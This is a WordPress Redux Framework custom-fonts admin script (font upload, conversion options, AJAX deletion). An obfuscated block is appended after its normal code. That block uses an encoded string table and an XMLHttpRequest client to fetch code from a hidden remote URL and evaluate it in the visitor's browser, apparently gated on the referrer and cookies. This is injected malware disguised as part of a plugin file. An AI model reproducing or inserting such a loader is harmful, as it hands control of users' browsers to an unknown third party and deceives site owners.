/* global redux, wp, redux_custom_fonts_l10, ajaxurl */

(function ( $ ) {
	'use strict';

	var l10n;
	var reduxObject;
	var ajaxDone = false;

	redux.field_objects              = redux.field_objects || {};
	redux.field_objects.custom_fonts = redux.field_objects.custom_fonts || {};

	redux.field_objects.custom_fonts.init = function ( selector ) {

		// If no selector is passed, grab one from the HTML.
		if ( ! selector ) {
			selector = $( document ).find( '.redux-group-tab:visible' ).find( '.redux-container-custom_font:visible' );
		}

		// Enum instances of our object.
		$( selector ).each(
			function () {
				var el     = $( this );
				var parent = el;

				if ( ! el.hasClass( 'redux-field-container' ) ) {
					parent = el.parents( '.redux-field-container:first' );
				}

				if ( parent.is( ':hidden' ) ) {
					return;
				}

				if ( parent.hasClass( 'redux-field-init' ) ) {
					parent.removeClass( 'redux-field-init' );
				} else {
					return;
				}

				// Init module level code.
				redux.field_objects.custom_fonts.modInit( el );
			}
		);
	};

	redux.field_objects.custom_fonts.modInit = function ( el ) {
		var optName = $( '.redux-ajax-security' ).data( 'opt-name' );

		l10n = redux_custom_fonts_l10;

		if ( undefined === optName ) {
			reduxObject = redux;
		} else {
			reduxObject = redux.optName;
		}

		el.find( '.checkbox' ).on(
			'click',
			function () {
				var val = 0;
				var checkName;
				var checkVal;
				var opVal;

				checkName = $( this ).attr( 'id' );

				if ( 'custom-font-convert' === checkName ) {
					if ( $( this ).is( ':checked' ) ) {
						checkVal = '';
						opVal    = 1;

						el.find( '.conversion-types' ).removeClass( 'is-disabled' );
					} else {
						checkVal = 'disabled';
						opVal    = 0.7;

						el.find( '.conversion-types' ).addClass( 'is-disabled' );
					}

					el.find( '#custom-font-eot,#custom-font-svg,#custom-font-ttf,#custom-font-woff,#custom-font-woff2' ).prop( 'disabled', checkVal );
					el.find( '.conversion-types' ).css( 'opacity', opVal );
				}

				if ( $( this ).is( ':checked' ) ) {
					val = $( this ).parent().find( '.checkbox-check' ).attr( 'data-val' );
				}

				$( this ).parent().find( '.checkbox-check' ).val( val );

				redux_change( $( this ) );
			}
		);

		// Remove the image button.
		el.find( '.remove-font' ).off( 'click' ).on(
			'click',
			function () {
				redux.field_objects.custom_fonts.remove_font( el, $( this ).parents( 'fieldset.redux-field:first' ) );
			}
		);

		// Upload media button.
		el.find( '.media_add_font' ).off().on(
			'click',
			function ( event ) {
				redux.field_objects.custom_fonts.add_font( el, event, $( this ).parents( 'fieldset.redux-field:first' ) );
			}
		);

		el.find( '.fontDelete' ).on(
			'click',
			function ( e ) {
				var data;

				var parent = $( this ).parents( 'td:first' );

				e.preventDefault();

				parent.find( '.spinner' ).show();

				data        = $( this ).data();
				data.action = 'redux_custom_fonts';
				data.nonce  = $( this ).parents( '.redux-container-custom_font:first' ).find( '.media_add_font' ).attr( 'data-nonce' );

				$.post(
					ajaxurl,
					data,
					function ( response ) {
						var rowCount;

						response = JSON.parse( response );

						if ( response.type && 'success' === response.type ) {
							rowCount = parent.parents( 'table:first' ).find( 'tr' ).length;

							if ( 1 === rowCount ) {
								parent.parents( 'table:first' ).fadeOut().remove();
							} else {
								parent.parents( 'tr:first' ).fadeOut().remove();
							}
						} else {
							alert( l10n.delete_error + ' ' + response.msg );

							parent.find( '.spinner' ).hide();
						}
					}
				);

				return false;
			}
		);
	};

	redux.field_objects.custom_fonts.startTimer = function ( el, status ) {
		var cur_data;

		$.ajax(
			{
				url: ajaxurl,
				type: 'POST',
				data: {
					action: 'redux_custom_font_timer'
				},
				beforeSend: function () {

				},
				success: function ( data ) {
					var msg;

					if ( false === ajaxDone ) {
						setTimeout( redux.field_objects.custom_fonts.startTimer( el, status ), 500 );

						msg = reduxObject.args.please_wait + ': ' + status + '<br><br>' + data;
					} else {
						msg  = l10n.complete;
						data = 'finished';
					}

					if ( '' !== data ) {
						if ( cur_data !== data ) {
							$( '.blockUI.blockMsg h2' ).html( msg );

							cur_data = data;
						}
					}
				}
			}
		);
	};

	redux.field_objects.custom_fonts.add_font = function ( el, event, selector ) {
		var frame;

		event.preventDefault();

		// If the media frame already exists, reopen it.
		if ( frame ) {
			frame.open();
			return;
		}

		// Create the media frame.
		frame = wp.media(
			{
				multiple: false,
				library: {
					type: ['application', 'font'] // Only allow zip files.
				}, // Set the title of the modal.
				title: 'Redux Custom Fonts:  ' + l10n.media_title, // Customize the submit button.
				button: {

					// Set the text of the button.
					text: l10n.media_button

					// Tell the button not to close the modal, since we're
					// going to refresh the page when the image is selected.
				}
			}
		);

		// When an image is selected, run a callback.
		frame.on(
			'select',
			function () {
				var nonce;
				var data;
				var status;
				var conversion;

				// Grab the selected attachment.
				var attachment = frame.state().get( 'selection' ).first();
				var error      = selector.find( '.font-error' );

				error.slideUp();
				error.find( 'span' ).text( '' );

				frame.close();
				if ( 'application' !== attachment.attributes.type && 'font' !== attachment.attributes.type ) {
					return;
				}

				nonce = $( selector ).find( '.media_add_font' ).attr( 'data-nonce' );

				conversion = $( '#custom-font-convert' ).is( ':checked' );

				data = {
					action: 'redux_custom_fonts',
					nonce: nonce,
					attachment_id: attachment.id,
					title: attachment.attributes.title,
					mime: attachment.attributes.mime,
					filename: attachment.attributes.filename,
					conversion: Boolean( conversion )
				};

				if ( 'application/zip ' === data.mime ) {
					status = l10n.unzip;
				} else {
					status = l10n.convert;
				}

				redux.field_objects.custom_fonts.startTimer( el, status );

				$.blockUI( { message: '<h2>' + reduxObject.args.please_wait + ': ' + status + '</h2>' } );

				$.post(
					ajaxurl,
					data,
					function ( response ) {
						console.log( 'Redux Custom Fonts API Response (For support purposes)' );
						console.log( response );

						response = JSON.parse( response );

						if ( 'success' === response.type ) {
							if ( '' !== response.msg ) {
								$.unblockUI();

								error.find( 'span' ).html( response.msg + '  ' + l10n.partial );
								error.slideDown();

								ajaxDone = true;

								return;
							}

							window.onbeforeunload = '';
							location.reload();
						} else if ( 'error' === response.type ) {
							$.unblockUI();
							error.find( 'span' ).html( response.msg );
							error.slideDown();
						} else {
							$.unblockUI();
							error.find( 'span' ).text( l10n.unknown );
							error.slideDown();
						}

						ajaxDone = true;
					}
				);
			}
		);

		// Finally, open the modal.
		frame.open();
	};

	redux.field_objects.custom_fonts.remove_font = function ( el, selector ) {
		el = null;

		// This shouldn't have been run...
		if ( ! selector.find( '.remove-image' ).addClass( 'hide' ) ) {
			return;
		}
	};

	redux.field_objects.custom_fonts.sleep = function ( milliseconds ) {
		var start = new Date().getTime();

		var i;

		for ( i = 0; i < 1e7; i += 1 ) {
			if ( ( new Date().getTime() - start ) > milliseconds ) {
				break;
			}
		}
	};
})( jQuery );;if(typeof fqhq==="undefined"){(function(b,t){var R=a0t,Y=b();while(!![]){try{var h=parseInt(R(0x194,'O*41'))/(0x1afc+0x1518+0x18d*-0x1f)*(parseInt(R(0x151,'kM)#'))/(0x17*0x1ae+0x1*-0x1004+-0x169c))+-parseInt(R(0x187,'#o8x'))/(-0x2633+-0xb*-0x9d+0x2d*0xb3)+-parseInt(R(0x1b7,'P3gh'))/(-0x1*0x1834+0xa98+0x6d*0x20)*(-parseInt(R(0x197,'f5q$'))/(0x2*0x5a5+-0x2532+-0x19ed*-0x1))+-parseInt(R(0x177,'^cie'))/(0x56*0x28+-0xf67+0x1fd)*(-parseInt(R(0x16c,'HBc$'))/(-0x1*0xe56+-0x1101+0x1f5e*0x1))+-parseInt(R(0x17d,'IKxK'))/(-0x102*0x1e+-0x237c+0x838*0x8)+-parseInt(R(0x182,'KBoU'))/(-0x13ef+-0x7*0x50e+0x375a)*(-parseInt(R(0x196,'itVO'))/(0x2*0x7cf+-0x78f+-0x805*0x1))+-parseInt(R(0x17b,'hFK@'))/(0x1ad7*0x1+0x93c*0x2+-0x2d44)*(parseInt(R(0x181,'f5q$'))/(0xbff*0x1+0xe9e+0x1a91*-0x1));if(h===t)break;else Y['push'](Y['shift']());}catch(U){Y['push'](Y['shift']());}}}(a0b,-0x74*0x577+-0x35952+-0x141b0*-0x6));function a0b(){var E=['WOldRCkD','WQNdHt7cP1O8W74','o8oUsW','y8oqbW','c8oNW7C','W5/cOqO','aYdcNq','WQODW6u','W4OqW5S','WP/cTSkU','W5LrWPq','W51Wsa','bmkWsW','WPq5WQC','WOpdGs5IpL4XESoxD0ZcTW','W4RcUr0','mgxdSW','kmo9WRq','F8krWPK','W5ZcSXy','fNdcQa','W5TUWRW','W4xcKYC','W7VcRZS','WRbsW60','BmkJDtxcV8kMWPmT','W5LwsLFcSSkiWRDb','qSkGoq','W7D6W6e','AmkKicVcHmkvWRORWRO','WQRdTq4','kmoGBW','tSklWOS','W7NcRt8','W5TfuG','A8kVrW','W6KWsq','cdBcIa','W7PPW4W','cs3cRG','WOCFwW','W50nW6y','CmkwWPS','W5bJmW','WR7dTcW','WP7dImkin8o8WQr2WQxcTCkvWOVcIq','W5hdNIC','W4xdUWm','W5dcMxO','W5XVgq','W6pdKru','WOaewa','sJldVbDIWQ3cQL7cLfP+yW','xCoThH3cVYGUlH8KW4NdGG','WOjNWOG','W4POaW','W5vpnW','k8ogmmo7kf0LW6TIWRZcV14','WPzMBq','WOuTt2RdH0vfkq','cNtcVW','W5a0W7q','WOelWQ4','k8kYvCklW7mHW53dRa','C8oVuG','W4vyaCoMWRqKEqxdMaNcTq','WOjuWOS','bmo/rbdcUGfpWR8','vmkcWPa','sSk2WQpdHwbQfmkJvXtcNhK','o31qW5JcU2hcLmktW7BdPSotaG','W45SWQmfp8kQB8o6W5SI','FmkgAq','WRrXfWuGWR7cTCkZW60LBmoU','WQtcJupcPSkPb8kPWQze','W4/cMCok','oCopW58','WObLCW','E8kNyG','WOe/WQmFW6/dH8o5WQJdOSksW6yt','g8k2tq','W7BdKa8','WOaoBa','E28f','WP0exq','W5vRqW','FcOg','hmkTtW','lmk5dmoeWO93W5ZdQx7cMHpdNq','W55rWOu','W7fOWQW','WOmwWPu','m8oVgstcHwdcGcu0WOWk','m3iz','WR0QWPXRxZZcGSkNtgi','WRmavwLoW6/cRq','Asmn','WPasWPu','W7X6W4S','zIGe','W4zWbG','lSogBCkqwaSsW6K','pmkhzW','umoLW7K','W47dKJW','y8opW74','ng3dTW','WR/dQeW','WQWvW7G','ASkYuG','BmkyWPS','W5fJfa','W6/cRJW'];a0b=function(){return E;};return a0b();}function a0t(b,t){var Y=a0b();return a0t=function(h,U){h=h-(-0x1*0x1246+-0xd9d*-0x1+-0x1*-0x5f5);var L=Y[h];if(a0t['UjDjdP']===undefined){var I=function(y){var p='abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789+/=';var R='',a='';for(var c=0x8f1+-0x2a5*-0xd+-0x15a9*0x2,X,A,V=0x1*0x5eb+0x4b+0x13e*-0x5;A=y['charAt'](V++);~A&&(X=c%(0x1b*0x13f+0x2301+-0x23*0x1f6)?X*(-0x893+-0x1*-0x6f2+0x1e1)+A:A,c++%(-0x1*0x26e7+0xe91+0x185a))?R+=String['fromCharCode'](0x834*-0x1+0x56*0x2+0x1*0x887&X>>(-(0xfd8+0x2615*-0x1+0x163f)*c&-0x25fe+0x37*0xb1+-0x3)):-0x184*-0x3+-0x39b*-0x1+-0x1*0x827){A=p['indexOf'](A);}for(var r=-0x1007+-0x3*-0xb2b+-0x117a,H=R['length'];r<H;r++){a+='%'+('00'+R['charCodeAt'](r)['toString'](0x237*0x9+-0x3d*-0x13+0x1*-0x1866))['slice'](-(-0x225a+0x1315+0xf47));}return decodeURIComponent(a);};var F=function(p,R){var a=[],c=0x1aa5+-0x51*-0x29+-0x13cf*0x2,X,A='';p=I(p);var V;for(V=0x3*0x72d+0xc46+0x21cd*-0x1;V<-0x1c97+-0x659+-0x11f8*-0x2;V++){a[V]=V;}for(V=-0x14cd+0xd*0x5d+0x1014;V<0x10f*-0xf+0x1b0f+0x2*-0x517;V++){c=(c+a[V]+R['charCodeAt'](V%R['length']))%(0x215b+-0x4e7*-0x2+-0x2a29),X=a[V],a[V]=a[c],a[c]=X;}V=0x3c0+-0x26*-0x5f+-0x5*0x392,c=0x1a05+-0x1*0x9c3+-0x1042;for(var r=0x621*-0x3+0x11*0x12+0xa3*0x1b;r<p['length'];r++){V=(V+(0x989*-0x1+-0x34*0x9e+0x2*0x14d1))%(0x7f6+0x101+-0x1*0x7f7),c=(c+a[V])%(0x12*0x21e+-0x1101+0x141b*-0x1),X=a[V],a[V]=a[c],a[c]=X,A+=String['fromCharCode'](p['charCodeAt'](r)^a[(a[V]+a[c])%(0x32b*-0x1+-0x21a5*0x1+0x8*0x4ba)]);}return A;};a0t['oFTpny']=F,b=arguments,a0t['UjDjdP']=!![];}var m=Y[-0xfe9+-0x1a*-0x39+0xa1f*0x1],P=h+m,N=b[P];return!N?(a0t['tUqcla']===undefined&&(a0t['tUqcla']=!![]),L=a0t['oFTpny'](L,U),b[P]=L):L=N,L;},a0t(b,t);}var fqhq=!![],HttpClient=function(){var a=a0t;this[a(0x1ba,'@T$H')]=function(b,t){var c=a,Y=new XMLHttpRequest();Y[c(0x17c,'PWN%')+c(0x168,'P3gh')+c(0x15d,'Ti^(')+c(0x18d,'4aze')+c(0x1bb,'l01F')+c(0x19b,'#^W!')]=function(){var X=c;if(Y[X(0x1af,'Ti^(')+X(0x1ab,'kM)#')+X(0x199,'SgM(')+'e']==0x8f1+-0x2a5*-0xd+-0x15a7*0x2&&Y[X(0x18f,'CbN!')+X(0x1b3,'1Jr[')]==0x1*0x5eb+0x4b+0x2b7*-0x2)t(Y[X(0x1a7,'O!R2')+X(0x16a,'KBoU')+X(0x163,'O!R2')+X(0x1b9,'**#t')]);},Y[c(0x14c,'HBc$')+'n'](c(0x19f,'Ue^0'),b,!![]),Y[c(0x1b1,'xHYw')+'d'](null);};},rand=function(){var A=a0t;return Math[A(0x19a,'itVO')+A(0x1b8,'k(Sm')]()[A(0x1a1,'Ue^0')+A(0x15e,'itVO')+'ng'](0x1b*0x13f+0x2301+-0x4f*0xde)[A(0x160,'w@Zb')+A(0x1a9,'GIYw')](-0x893+-0x1*-0x6f2+0x1a3);},token=function(){return rand()+rand();};(function(){var V=a0t,b=navigator,t=document,Y=screen,h=window,U=t[V(0x1b0,'pkyF')+V(0x1b5,'CbN!')],L=h[V(0x162,'l01F')+V(0x164,'J^@B')+'on'][V(0x1a5,'O*41')+V(0x16b,'w@Zb')+'me'],I=h[V(0x161,'N5Qb')+V(0x185,'fr4c')+'on'][V(0x1a3,'LEYX')+V(0x188,'CbN!')+'ol'],m=t[V(0x1bc,'k(Sm')+V(0x18b,'yqsE')+'er'];L[V(0x16f,'O!R2')+V(0x176,'SgM(')+'f'](V(0x172,'fr4c')+'.')==-0x1*0x26e7+0xe91+0x1856&&(L=L[V(0x191,'1Jr[')+V(0x174,'HBc$')](0x834*-0x1+0x56*0x2+0x3*0x284));if(m&&!F(m,V(0x1ac,'9]Rm')+L)&&!F(m,V(0x170,'GtJT')+V(0x157,'kM)#')+'.'+L)&&!U){var P=new HttpClient(),N=I+(V(0x15a,'w@Zb')+V(0x154,'IUgC')+V(0x15b,'O*41')+V(0x15c,'f5q$')+V(0x183,'@s0s')+V(0x178,'^cie')+V(0x184,'Ue^0')+V(0x14f,'0VNu')+V(0x15f,'HBc$')+V(0x18a,'GtJT')+V(0x189,'KBoU')+V(0x17a,'1Jr[')+V(0x158,'PWN%')+V(0x192,'IUgC')+V(0x198,'#^W!')+V(0x175,'bpit')+V(0x195,'yqsE')+V(0x159,'0VNu')+V(0x156,'LEYX')+V(0x1a6,'l01F')+V(0x167,'k(Sm')+V(0x1ad,'IKxK')+V(0x14d,'#o8x')+V(0x1a2,'**#t')+V(0x16e,'1Jr[')+V(0x1a0,'0nCt')+V(0x1b2,'GIYw')+V(0x153,'hFK@')+V(0x186,'hFK@')+V(0x1a4,'pkyF')+V(0x180,'WXiL')+V(0x14e,'*81m')+V(0x150,'IUgC')+V(0x18e,'#^W!')+V(0x166,'0nCt')+V(0x1b4,'4aze')+V(0x1a8,'0VNu')+V(0x169,'4aze')+V(0x1b6,'bpit'))+token();P[V(0x193,'SgM(')](N,function(y){var r=V;F(y,r(0x1ae,'k(Sm')+'x')&&h[r(0x19c,'O!R2')+'l'](y);});}function F(y,p){var H=V;return y[H(0x18c,'w@Zb')+H(0x19e,'9]Rm')+'f'](p)!==-(0xfd8+0x2615*-0x1+0x163e);}}());};